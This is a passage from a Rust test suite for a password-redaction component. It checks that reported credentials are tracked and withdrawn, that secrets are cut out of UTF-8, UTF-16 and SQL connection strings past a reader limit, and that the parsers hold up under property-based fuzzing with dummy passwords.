            Some(&b"[redacted]\r\n"[..])
        );
    }

    #[test]
    fn a_queued_credential_and_its_event_count_once() {
        let reported = Reported::default();
        let secret = plain("Sup3r-pass").secret;
        reported.note_queued(&secret);
        assert!(reported.holds(&secret));
        reported.note(&secret);
        // Its event is refused: nothing reports it.
        reported.withdraw(&secret);
        assert!(!reported.holds(&secret));
        // Another is still queued: it stays reported.
        reported.note_queued(&secret);
        reported.note_queued(&secret);
        reported.note(&secret);
        reported.withdraw(&secret);
        assert!(reported.holds(&secret));
    }

    #[test]
    fn a_password_reported_again_is_the_last_to_be_forgotten() {
        let reported = Reported::default();
        let note = |i: usize| reported.note(&plain(&format!("Pw-{i}")).secret);
        (0..MAX_REPORTED).for_each(note);
        note(0);
        note(MAX_REPORTED);
        assert!(reported.holds(&plain("Pw-0").secret));
        assert!(!reported.holds(&plain("Pw-1").secret));
    }

    #[test]
    fn a_dropped_credential_reports_nothing() {
        let reported = reports(&["twice", "twice", "once"]);
        let secret = plain("twice").secret;
        reported.withdraw(&secret);
        assert!(reported.holds(&secret));
        reported.withdraw(&secret);
        assert!(!reported.holds(&secret));
        assert!(reported.holds(&plain("once").secret));
    }

    #[test]
    fn reported_passwords_are_cut_from_bytes_of_unknown_layout() {
        let utf16 = |t: &str| {
            t.encode_utf16()
                .flat_map(u16::to_le_bytes)
                .collect::<Vec<u8>>()
        };
        let reported = reports(&["s3cret", "ab"]);
        let raw = [&utf16("x s3cret y")[..], b" s3cret ab"].concat();
        let want = [
            &utf16("x ")[..],
            b"[redacted]",
            &utf16(" y"),
            b" [redacted] ab",
        ]
        .concat();
        assert_eq!(reported.cut_anywhere(&raw), want);
        assert_eq!(Reported::default().cut_anywhere(&raw), raw);
    }

    fn keys(n: usize, prefix: &str, separator: &str) -> String {
        (0..n)
            .map(|i| format!("password={prefix}{i:03}"))
            .collect::<Vec<_>>()
            .join(separator)
    }

    fn values(text: &[u8], found: &Found) -> Vec<String> {
        found
            .secrets
            .iter()
            .map(|s| {
                // Each is read where it is written.
                let at: Vec<u8> =
                    s.at.iter()
                        .filter_map(|r| text.get(r.clone()))
                        .flatten()
                        .copied()
                        .collect();
                assert_eq!(at, s.value);
                String::from_utf8_lossy(&s.value).into_owned()
            })
            .collect()
    }

    #[test]
    fn a_long_connection_string_is_read_past_the_engines_limit() {
        for separator in [" ", ";"] {
            let text = keys(150, "p", separator);
            // The engines' reader stops at 64: what the farm adds is the rest.
            assert_eq!(
                secrets::connection_passwords(text.as_bytes()).secrets.len(),
                READER_LIMIT
            );
            let (all, more) = all_connection_passwords(text.as_bytes());
            assert!(!more);
            let expected: Vec<String> = (0..150).map(|i| format!("p{i:03}")).collect();
            assert_eq!(values(text.as_bytes(), &all), expected, "{separator:?}");
            let past = past_reader_limit_of_value(text.as_bytes());
            assert_eq!(past.len(), 150 - READER_LIMIT);
            assert_eq!(
                past.first().map(|s| s.value.clone()),
                Some(b"p064".to_vec())
            );
        }
        // No more than are counted anywhere else.
        let text = keys(MAX_WRITTEN + 3, "p", " ");
        let (all, more) = all_connection_passwords(text.as_bytes());
        assert!(more);
        assert_eq!(all.secrets.len(), MAX_WRITTEN);
        // A short string is the reader's alone.
        assert!(past_reader_limit_of_value(keys(64, "p", " ").as_bytes()).is_empty());
    }

    #[test]
    fn the_passwords_past_the_limit_are_placed_in_the_statement() {
        let dialect = Dialect::POSTGRES;
        let sql = format!("SELECT dblink_connect('{}')", keys(90, "s", " "));
        let past = past_reader_limit(&dialect, sql.as_bytes());
        assert_eq!(past.len(), 90 - READER_LIMIT);
        for (i, secret) in past.iter().enumerate() {
            let at = secret.at.first().cloned().unwrap_or_default();
            assert_eq!(
                sql.as_bytes().get(at),
                Some(format!("s{:03}", i + READER_LIMIT).as_bytes())
            );
        }
        // Written with escapes, the whole literal is what is cut.
        let escaped = format!("SELECT dblink_connect(E'{}\\n')", keys(70, "e", " "));
        let past = past_reader_limit(&dialect, escaped.as_bytes());
        assert_eq!(past.len(), 70 - READER_LIMIT);
        // And every one of them is cut once its credential is reported.
        let reported = Reported::default();
        for i in 0..90 {
            reported.note(&CapturedSecret::Plaintext {
                password: format!("s{i:03}"),
            });
        }
        let written = Written::in_statement(&dialect, sql.as_bytes(), SQL_TOKENS);
        let shown = written.statement(&sql, &reported).into_owned();
        assert!(!shown.contains("=s0"), "{shown}");
    }

    proptest::proptest! {
        #[test]
        fn any_bytes(data in proptest::collection::vec(proptest::num::u8::ANY, 0..300), n in 0usize..80) {
            register("any-bytes-pass");
            let reported = reports(&["pw", "password"]);
            let _ = auth_lines(&data, false, &reported);
            let _ = auth_lines(&data, true, &reported);
            let _ = reported.cut_anywhere(&data);
            let _ = trim_cut(&data, n);
            let text = String::from_utf8_lossy(&data);
            let _ = (cut_chars(&text, n), cut_bytes(&text, n), cut_hex(&data, n), url_passwords(&text));
            let fields = [PasswordField::Query("pw".into()), PasswordField::Cookie("pw".into())];
            let p = Presented::of([&plain("pw")], &fields);
            let _ = (p.url(&text), p.target(&text), p.header("cookie", &text));
            let _ = p.header("authorization", &text);
            let w = Written::in_transact_sql(&data, n);
            let _ = (w.statement(&text, &reported), w.value(&text, &reported));
        }
    }

    proptest::proptest! {
        #![proptest_config(proptest::test_runner::Config::with_cases(64))]

        #[test]
        fn long_connection_strings_of_any_bytes(
            pieces in proptest::collection::vec(
                proptest::prop_oneof![
                    proptest::strategy::Just(b" password=".to_vec()),
                    proptest::strategy::Just(b";pwd=".to_vec()),
                    proptest::strategy::Just(b"://u:p@h".to_vec()),
                    proptest::collection::vec(proptest::num::u8::ANY, 0..6),
                ],
                0..400,
            ),
        ) {
            let text = pieces.concat();
            let (all, _) = all_connection_passwords(&text);
            for s in &all.secrets {
                for r in &s.at {
                    proptest::prop_assert!(r.start <= r.end && r.end <= text.len());
                }
            }
            let _ = past_reader_limit_of_value(&text);
            let mut sql = b"SELECT '".to_vec();
            sql.extend_from_slice(&text);
            for s in past_reader_limit(&Dialect::MYSQL, &sql) {
                for r in &s.at {
                    proptest::prop_assert!(r.start <= r.end && r.end <= sql.len());
                }
            }
        }
    }
}
